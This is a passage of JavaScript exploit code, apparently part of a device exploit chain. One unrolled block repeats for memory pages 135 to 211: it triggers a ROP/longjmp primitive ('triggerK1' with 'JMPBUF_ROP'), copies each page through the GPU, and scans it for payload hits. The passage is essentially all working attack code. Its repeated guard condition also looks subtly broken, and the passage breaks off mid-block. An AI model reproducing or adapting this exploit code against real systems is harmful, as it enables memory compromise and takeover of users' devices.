      p12_setup_gpu_copy(p12fdPageVa(135), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[135] = ss;
      if (ss.pays > 0) p12fdPayPages.push(135);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(136), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[136] = ss;
      if (ss.pays > 0) p12fdPayPages.push(136);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(137), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[137] = ss;
      if (ss.pays > 0) p12fdPayPages.push(137);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(138), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[138] = ss;
      if (ss.pays > 0) p12fdPayPages.push(138);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(139), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[139] = ss;
      if (ss.pays > 0) p12fdPayPages.push(139);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(140), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[140] = ss;
      if (ss.pays > 0) p12fdPayPages.push(140);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(141), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[141] = ss;
      if (ss.pays > 0) p12fdPayPages.push(141);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(142), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[142] = ss;
      if (ss.pays > 0) p12fdPayPages.push(142);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(143), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[143] = ss;
      if (ss.pays > 0) p12fdPayPages.push(143);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(144), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[144] = ss;
      if (ss.pays > 0) p12fdPayPages.push(144);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(145), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[145] = ss;
      if (ss.pays > 0) p12fdPayPages.push(145);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(146), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[146] = ss;
      if (ss.pays > 0) p12fdPayPages.push(146);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(147), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[147] = ss;
      if (ss.pays > 0) p12fdPayPages.push(147);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(148), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[148] = ss;
      if (ss.pays > 0) p12fdPayPages.push(148);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(149), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[149] = ss;
      if (ss.pays > 0) p12fdPayPages.push(149);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(150), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[150] = ss;
      if (ss.pays > 0) p12fdPayPages.push(150);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(151), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[151] = ss;
      if (ss.pays > 0) p12fdPayPages.push(151);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(152), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[152] = ss;
      if (ss.pays > 0) p12fdPayPages.push(152);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(153), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[153] = ss;
      if (ss.pays > 0) p12fdPayPages.push(153);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(154), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[154] = ss;
      if (ss.pays > 0) p12fdPayPages.push(154);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(155), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[155] = ss;
      if (ss.pays > 0) p12fdPayPages.push(155);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(156), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[156] = ss;
      if (ss.pays > 0) p12fdPayPages.push(156);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(157), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[157] = ss;
      if (ss.pays > 0) p12fdPayPages.push(157);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(158), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[158] = ss;
      if (ss.pays > 0) p12fdPayPages.push(158);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(159), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[159] = ss;
      if (ss.pays > 0) p12fdPayPages.push(159);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(160), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[160] = ss;
      if (ss.pays > 0) p12fdPayPages.push(160);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(161), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[161] = ss;
      if (ss.pays > 0) p12fdPayPages.push(161);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(162), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[162] = ss;
      if (ss.pays > 0) p12fdPayPages.push(162);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(163), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[163] = ss;
      if (ss.pays > 0) p12fdPayPages.push(163);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(164), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[164] = ss;
      if (ss.pays > 0) p12fdPayPages.push(164);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(165), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[165] = ss;
      if (ss.pays > 0) p12fdPayPages.push(165);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(166), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[166] = ss;
      if (ss.pays > 0) p12fdPayPages.push(166);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(167), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[167] = ss;
      if (ss.pays > 0) p12fdPayPages.push(167);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(168), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[168] = ss;
      if (ss.pays > 0) p12fdPayPages.push(168);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(169), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[169] = ss;
      if (ss.pays > 0) p12fdPayPages.push(169);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(170), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[170] = ss;
      if (ss.pays > 0) p12fdPayPages.push(170);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(171), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[171] = ss;
      if (ss.pays > 0) p12fdPayPages.push(171);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(172), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[172] = ss;
      if (ss.pays > 0) p12fdPayPages.push(172);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(173), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[173] = ss;
      if (ss.pays > 0) p12fdPayPages.push(173);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(174), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[174] = ss;
      if (ss.pays > 0) p12fdPayPages.push(174);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(175), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[175] = ss;
      if (ss.pays > 0) p12fdPayPages.push(175);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(176), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[176] = ss;
      if (ss.pays > 0) p12fdPayPages.push(176);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(177), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[177] = ss;
      if (ss.pays > 0) p12fdPayPages.push(177);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(178), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[178] = ss;
      if (ss.pays > 0) p12fdPayPages.push(178);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(179), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[179] = ss;
      if (ss.pays > 0) p12fdPayPages.push(179);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(180), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[180] = ss;
      if (ss.pays > 0) p12fdPayPages.push(180);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(181), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[181] = ss;
      if (ss.pays > 0) p12fdPayPages.push(181);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(182), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[182] = ss;
      if (ss.pays > 0) p12fdPayPages.push(182);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(183), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[183] = ss;
      if (ss.pays > 0) p12fdPayPages.push(183);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(184), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[184] = ss;
      if (ss.pays > 0) p12fdPayPages.push(184);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(185), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[185] = ss;
      if (ss.pays > 0) p12fdPayPages.push(185);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(186), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[186] = ss;
      if (ss.pays > 0) p12fdPayPages.push(186);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(187), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[187] = ss;
      if (ss.pays > 0) p12fdPayPages.push(187);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(188), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[188] = ss;
      if (ss.pays > 0) p12fdPayPages.push(188);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(189), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[189] = ss;
      if (ss.pays > 0) p12fdPayPages.push(189);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(190), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[190] = ss;
      if (ss.pays > 0) p12fdPayPages.push(190);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(191), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[191] = ss;
      if (ss.pays > 0) p12fdPayPages.push(191);
      probePost('p12fd-scan-progress', 'p=191|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(192), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[192] = ss;
      if (ss.pays > 0) p12fdPayPages.push(192);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(193), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[193] = ss;
      if (ss.pays > 0) p12fdPayPages.push(193);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(194), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[194] = ss;
      if (ss.pays > 0) p12fdPayPages.push(194);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(195), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[195] = ss;
      if (ss.pays > 0) p12fdPayPages.push(195);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(196), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[196] = ss;
      if (ss.pays > 0) p12fdPayPages.push(196);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(197), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[197] = ss;
      if (ss.pays > 0) p12fdPayPages.push(197);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(198), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[198] = ss;
      if (ss.pays > 0) p12fdPayPages.push(198);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(199), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[199] = ss;
      if (ss.pays > 0) p12fdPayPages.push(199);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(200), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[200] = ss;
      if (ss.pays > 0) p12fdPayPages.push(200);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(201), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[201] = ss;
      if (ss.pays > 0) p12fdPayPages.push(201);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(202), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[202] = ss;
      if (ss.pays > 0) p12fdPayPages.push(202);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(203), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[203] = ss;
      if (ss.pays > 0) p12fdPayPages.push(203);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(204), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[204] = ss;
      if (ss.pays > 0) p12fdPayPages.push(204);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(205), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[205] = ss;
      if (ss.pays > 0) p12fdPayPages.push(205);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(206), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[206] = ss;
      if (ss.pays > 0) p12fdPayPages.push(206);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(207), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[207] = ss;
      if (ss.pays > 0) p12fdPayPages.push(207);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(208), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[208] = ss;
      if (ss.pays > 0) p12fdPayPages.push(208);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(209), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[209] = ss;
      if (ss.pays > 0) p12fdPayPages.push(209);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(210), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[210] = ss;
      if (ss.pays > 0) p12fdPayPages.push(210);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(211), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
